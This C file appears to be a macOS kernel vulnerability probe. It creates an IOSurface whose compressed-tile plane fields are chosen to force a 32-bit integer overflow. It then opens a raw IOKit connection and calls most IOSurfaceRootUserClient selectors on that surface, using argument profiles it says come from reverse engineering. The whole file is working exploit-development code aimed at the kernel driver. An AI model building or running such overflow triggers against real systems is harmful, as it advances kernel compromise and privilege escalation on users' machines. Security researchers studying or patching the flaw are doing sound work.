/*
 * iosurface_selector_sweep.c
 *
 * Sweeps ALL 64 IOSurfaceRootUserClient selectors on an overflow surface.
 * Creates the 32-bit integer overflow surface, looks it up on our IOKit
 * connection, then calls each selector with minimal safe arguments.
 *
 * Build (macOS arm64e, Homebrew clang):
 *   clang -framework IOKit -framework IOSurface -framework CoreFoundation \
 *         -o iosurface_selector_sweep iosurface_selector_sweep.c
 *
 * Run as root (IOKit raw connection requires it on some configs):
 *   sudo ./iosurface_selector_sweep
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <IOKit/IOKitLib.h>
#include <IOSurface/IOSurface.h>
#include <CoreFoundation/CoreFoundation.h>

/* Dispatch table profiles from static RE (64 entries, 40 bytes each) */
struct sel_profile {
    uint32_t scIn;
    uint32_t stIn;   /* 0xFFFFFFFF = variable */
    uint32_t scOut;
    uint32_t stOut;  /* 0xFFFFFFFF = variable */
};

static const struct sel_profile profiles[64] = {
    { 1, 0xFFFFFFFF, 0, 3176 }, /*  0: s_create_surface */
    { 1,          0, 0,    0 }, /*  1: s_release_surface */
    { 0,         12, 0, 3176 }, /*  2: s_lock_surface */
    { 0,         12, 0,    4 }, /*  3: s_unlock_surface */
    { 1,          0, 0, 3176 }, /*  4: s_lookup_surface */
    { 2,          0, 0,    0 }, /*  5 */
    { 0,         32, 0, 3176 }, /*  6 */
    { 2,          0, 0, 3176 }, /*  7 */
    { 1,          0, 1,    0 }, /*  8 */
    { 0, 0xFFFFFFFF, 0,    4 }, /*  9: set_value? */
    { 0, 0xFFFFFFFF, 0, 0xFFFFFFFF }, /* 10: copy_value? */
    { 0, 0xFFFFFFFF, 0,    4 }, /* 11: remove_value? */
    { 3,          0, 0,    0 }, /* 12 */
    { 0,          0, 0,   40 }, /* 13 */
    { 2,          0, 0,    0 }, /* 14 */
    { 2,          0, 0,    0 }, /* 15 */
    { 1,          0, 1,    0 }, /* 16 */
    { 0,         24, 0,    0 }, /* 17 */
    { 0,         24, 0,    0 }, /* 18 */
    { 0, 0xFFFFFFFF, 0,    0 }, /* 19 */
    { 2,          0, 1,    0 }, /* 20 */
    { 4,          0, 0,    0 }, /* 21 */
    { 2,          0, 0,    0 }, /* 22 */
    { 1,          0, 1,    0 }, /* 23 */
    { 0, 0xFFFFFFFF, 0,    0 }, /* 24 */
    { 1,          0, 1,    0 }, /* 25 */
    { 0, 0xFFFFFFFF, 0, 0xFFFFFFFF }, /* 26 */
    { 0,        160, 0,    0 }, /* 27 */
    { 1,          0, 0,  160 }, /* 28 */
    { 2,          0, 0,    0 }, /* 29 */
    { 1,          0, 0, 0xFFFFFFFF }, /* 30 */
    { 3,          0, 0,    0 }, /* 31 */
    { 0,          0, 1,    0 }, /* 32 */
    { 3,          0, 0,    0 }, /* 33 */
    { 1,          0, 0, 3176 }, /* 34 */
    { 2,          0, 1,    0 }, /* 35 */
    { 1,          0, 2,    0 }, /* 36 */
    { 2,          0, 0,    0 }, /* 37 */
    { 1,          0, 4,    0 }, /* 38 */
    { 5,          0, 0,    0 }, /* 39 */
    { 0,          0, 0,    0 }, /* 40 */
    { 1,          0, 0,    0 }, /* 41 */
    { 4,          0, 0,    0 }, /* 42 */
    { 0, 0xFFFFFFFF, 0,    0 }, /* 43 */
    { 1,          0, 0, 0xFFFFFFFF }, /* 44 */
    { 4,          0, 0,    0 }, /* 45 */
    { 0,         28, 0,    0 }, /* 46 */
    { 4,          0, 0,    0 }, /* 47 */
    { 3,          0, 0,    0 }, /* 48 */
    { 0, 0xFFFFFFFF, 2,    0 }, /* 49 */
    { 1, 0xFFFFFFFF, 0,    0 }, /* 50 */
    { 1, 0xFFFFFFFF, 0,    0 }, /* 51 */
    { 1,          0, 0, 0xFFFFFFFF }, /* 52 */
    { 2, 0xFFFFFFFF, 0,    0 }, /* 53 */
    { 2,          0, 2, 0xFFFFFFFF }, /* 54 */
    { 1,          0, 0,    0 }, /* 55 */
    { 1,          0, 0,    0 }, /* 56 */
    { 0, 0xFFFFFFFF, 0,    0 }, /* 57 */
    { 1,          0, 1,    0 }, /* 58 */
    { 2,          0, 0,    0 }, /* 59 */
    { 4,          0, 0,    0 }, /* 60 */
    { 5,          0, 3,    0 }, /* 61 */
    { 1,          0, 0,    0 }, /* 62 */
    { 1, 0xFFFFFFFF, 0, 3176 }, /* 63 */
};

static IOSurfaceRef create_overflow_surface(void) {
    CFMutableDictionaryRef props = CFDictionaryCreateMutable(
        kCFAllocatorDefault, 0,
        &kCFTypeDictionaryKeyCallBacks,
        &kCFTypeDictionaryValueCallBacks);

    int w = 64, h = 64, bpp = 4, bpr = w * bpp;
    int alloc = bpr * h;  /* 16384 */
    int pf = 0x42475241; /* BGRA */

    CFDictionarySetValue(props, kIOSurfaceWidth,
        CFNumberCreate(NULL, kCFNumberIntType, &w));
    CFDictionarySetValue(props, kIOSurfaceHeight,
        CFNumberCreate(NULL, kCFNumberIntType, &h));
    CFDictionarySetValue(props, kIOSurfaceBytesPerElement,
        CFNumberCreate(NULL, kCFNumberIntType, &bpp));
    CFDictionarySetValue(props, kIOSurfaceBytesPerRow,
        CFNumberCreate(NULL, kCFNumberIntType, &bpr));
    CFDictionarySetValue(props, kIOSurfaceAllocSize,
        CFNumberCreate(NULL, kCFNumberIntType, &alloc));
    CFDictionarySetValue(props, kIOSurfacePixelFormat,
        CFNumberCreate(NULL, kCFNumberIntType, &pf));

    /* Compressed tile overflow fields */
    int slice_count = 2;
    CFDictionarySetValue(props, CFSTR("IOSurfaceSliceCount"),
        CFNumberCreate(NULL, kCFNumberIntType, &slice_count));

    CFMutableDictionaryRef plane = CFDictionaryCreateMutable(
        kCFAllocatorDefault, 0,
        &kCFTypeDictionaryKeyCallBacks,
        &kCFTypeDictionaryValueCallBacks);

    int pw = 64, ph = 64, pbpr = 256, pbpe = 4;
    int tile_w = 1, tile_h = 1, bytes_per_tile = 1;
    int width_in_tiles = 65536;    /* overflow multiplier */
    int height_in_tiles = 65537;   /* overflow multiplier */
    int comp_type = 1;
    int tile_hdr_off = 0, tile_data_off = 0;
    int bytes_per_tile_hdr = 0;
    int data_region_per_slice = 65536;

    CFDictionarySetValue(plane, kIOSurfacePlaneWidth,
        CFNumberCreate(NULL, kCFNumberIntType, &pw));
    CFDictionarySetValue(plane, kIOSurfacePlaneHeight,
        CFNumberCreate(NULL, kCFNumberIntType, &ph));
    CFDictionarySetValue(plane, kIOSurfacePlaneBytesPerRow,
        CFNumberCreate(NULL, kCFNumberIntType, &pbpr));
    CFDictionarySetValue(plane, kIOSurfacePlaneBytesPerElement,
        CFNumberCreate(NULL, kCFNumberIntType, &pbpe));
    CFDictionarySetValue(plane, CFSTR("IOSurfacePlaneCompressedTileWidth"),
        CFNumberCreate(NULL, kCFNumberIntType, &tile_w));
    CFDictionarySetValue(plane, CFSTR("IOSurfacePlaneCompressedTileHeight"),
        CFNumberCreate(NULL, kCFNumberIntType, &tile_h));
    CFDictionarySetValue(plane, CFSTR("IOSurfacePlaneBytesPerTileData"),
        CFNumberCreate(NULL, kCFNumberIntType, &bytes_per_tile));
    CFDictionarySetValue(plane, CFSTR("IOSurfacePlaneWidthInCompressedTiles"),
        CFNumberCreate(NULL, kCFNumberIntType, &width_in_tiles));
    CFDictionarySetValue(plane, CFSTR("IOSurfacePlaneHeightInCompressedTiles"),
        CFNumberCreate(NULL, kCFNumberIntType, &height_in_tiles));
    CFDictionarySetValue(plane, CFSTR("IOSurfacePlaneCompressionType"),
        CFNumberCreate(NULL, kCFNumberIntType, &comp_type));
    CFDictionarySetValue(plane, CFSTR("IOSurfacePlaneCompressedTileHeaderRegionOffset"),
        CFNumberCreate(NULL, kCFNumberIntType, &tile_hdr_off));
    CFDictionarySetValue(plane, CFSTR("IOSurfacePlaneCompressedTileDataRegionOffset"),
        CFNumberCreate(NULL, kCFNumberIntType, &tile_data_off));
    CFDictionarySetValue(plane, CFSTR("IOSurfacePlaneBytesPerCompressedTileHeader"),
        CFNumberCreate(NULL, kCFNumberIntType, &bytes_per_tile_hdr));
    CFDictionarySetValue(plane, CFSTR("IOSurfacePlaneDataRegionBytesPerSlice"),
        CFNumberCreate(NULL, kCFNumberIntType, &data_region_per_slice));

    CFArrayRef planes = CFArrayCreate(NULL, (const void *[]){ plane }, 1, &kCFTypeArrayCallBacks);
    CFDictionarySetValue(props, kIOSurfacePlaneInfo, planes);

    IOSurfaceRef surf = IOSurfaceCreate(props);
    CFRelease(planes);
    CFRelease(plane);
    CFRelease(props);
    return surf;
}

int main(void) {
    printf("=== IOSurface Selector Sweep ===\n\n");

    /* Create overflow surface */
    IOSurfaceRef surf = create_overflow_surface();
    if (!surf) {
        fprintf(stderr, "Failed to create overflow surface\n");
        return 1;
    }
    uint32_t sid = IOSurfaceGetID(surf);
    printf("Overflow surface created: ID=%u, alloc=%zu\n",
           sid, IOSurfaceGetAllocSize(surf));

    /* Open raw IOKit connection */
    io_service_t service = IOServiceGetMatchingService(
        kIOMainPortDefault,
        IOServiceMatching("IOSurfaceRoot"));
    if (!service) {
        fprintf(stderr, "IOSurfaceRoot not found\n");
        return 1;
    }

    io_connect_t conn;
    kern_return_t kr = IOServiceOpen(service, mach_task_self(), 0, &conn);
    IOObjectRelease(service);
    if (kr != KERN_SUCCESS) {
        fprintf(stderr, "IOServiceOpen failed: 0x%x\n", kr);
        return 1;
    }

    /* Step 1: Lookup the surface to associate with our connection */
    {
        uint64_t sc_in[1] = { sid };
        uint8_t st_out[3176] = {0};
        size_t st_out_sz = sizeof(st_out);
        kr = IOConnectCallMethod(conn, 4,
            sc_in, 1, NULL, 0,
            NULL, NULL, st_out, &st_out_sz);
        printf("sel  4 (lookup): kr=0x%x  stOut=%zu\n\n", kr, st_out_sz);
        if (kr != KERN_SUCCESS) {
            fprintf(stderr, "Lookup failed — cannot proceed\n");
            return 1;
        }
    }

    /* Step 2: Sweep all selectors (skip 0=create, 1=release, 4=lookup) */
    printf("sel  kr           scOut  stOut  notes\n");
    printf("---  ----------   -----  -----  -----\n");

    for (int sel = 0; sel < 64; sel++) {
        /* Skip dangerous selectors */
        if (sel == 0) { printf("  %2d  SKIP (create)\n", sel); continue; }
        if (sel == 1) { printf("  %2d  SKIP (release)\n", sel); continue; }
        if (sel == 4) { printf("  %2d  SKIP (lookup, already done)\n", sel); continue; }

        const struct sel_profile *p = &profiles[sel];

        /* Prepare scalar inputs */
        uint64_t sc_in[6] = {0};
        uint32_t sc_in_cnt = p->scIn;
        if (sc_in_cnt > 6) sc_in_cnt = 6;
        /* First scalar is usually surface_id */
        if (sc_in_cnt >= 1) sc_in[0] = sid;
        /* For 2+ scalars, second is usually plane=0 */
        if (sc_in_cnt >= 2) sc_in[1] = 0;
        /* For 3+ scalars, third is often a small value */
        if (sc_in_cnt >= 3) sc_in[2] = 0;
        if (sc_in_cnt >= 4) sc_in[3] = 0;
        if (sc_in_cnt >= 5) sc_in[4] = 0;

        /* Prepare struct input */
        uint32_t st_in_sz = p->stIn;
        uint8_t st_in_buf[256] = {0};
        uint8_t *st_in_ptr = NULL;
        if (st_in_sz == 0xFFFFFFFF) {
            /* Variable-length: for set_value-like, build IOSurfaceValueArgs */
            /* {surface_id(4), field1(4), field2(4), data...} */
            memcpy(st_in_buf, &sid, 4);
            st_in_sz = 16; /* minimal */
            st_in_ptr = st_in_buf;
        } else if (st_in_sz > 0) {
            /* Fixed size struct: fill with surface_id at start */
            if (st_in_sz <= 256) {
                memcpy(st_in_buf, &sid, 4);
                st_in_ptr = st_in_buf;
            } else {
                st_in_sz = 0; /* too large, skip */
            }
        }

        /* Prepare outputs */
        uint64_t sc_out[6] = {0};
        uint32_t sc_out_cnt = p->scOut;
        if (sc_out_cnt > 6) sc_out_cnt = 6;

        uint32_t st_out_sz = p->stOut;
        uint8_t st_out_buf[4096] = {0};
        uint8_t *st_out_ptr = NULL;
        size_t st_out_actual = 0;
        if (st_out_sz == 0xFFFFFFFF) {
            st_out_actual = 4096;
            st_out_ptr = st_out_buf;
        } else if (st_out_sz > 0 && st_out_sz <= 4096) {
            st_out_actual = st_out_sz;
            st_out_ptr = st_out_buf;
        }

        kr = IOConnectCallMethod(conn, sel,
            sc_in_cnt > 0 ? sc_in : NULL, sc_in_cnt,
            st_in_ptr, st_in_sz,
            sc_out_cnt > 0 ? sc_out : NULL,
            sc_out_cnt > 0 ? &sc_out_cnt : NULL,
            st_out_ptr, st_out_ptr ? &st_out_actual : NULL);

        const char *note = "";
        if (kr == 0) note = "SUCCESS";
        else if (kr == 0xe00002c2) note = "BAD_ARG";
        else if (kr == 0xe00002bc) note = "UNSUPPORTED";
        else if (kr == 0xe00002cd) note = "NOT_PERMITTED";

        printf("  %2d  0x%08x   %5u  %5zu  %s",
               sel, kr, sc_out_cnt, st_out_actual, note);

        /* Print scalar outputs if any */
        if (kr == 0 && sc_out_cnt > 0) {
            printf("  sc_out=[");
            for (uint32_t i = 0; i < sc_out_cnt; i++)
                printf("%s0x%llx", i ? "," : "", sc_out[i]);
            printf("]");
        }

        /* Print first few bytes of struct output if success */
        if (kr == 0 && st_out_actual > 0 && st_out_ptr) {
            printf("  stOut[0:16]=");
            for (size_t i = 0; i < 16 && i < st_out_actual; i++)
                printf("%02x", st_out_ptr[i]);
        }

        printf("\n");
    }

    printf("\n=== Sweep complete ===\n");

    IOServiceClose(conn);
    CFRelease(surf);
    return 0;
}
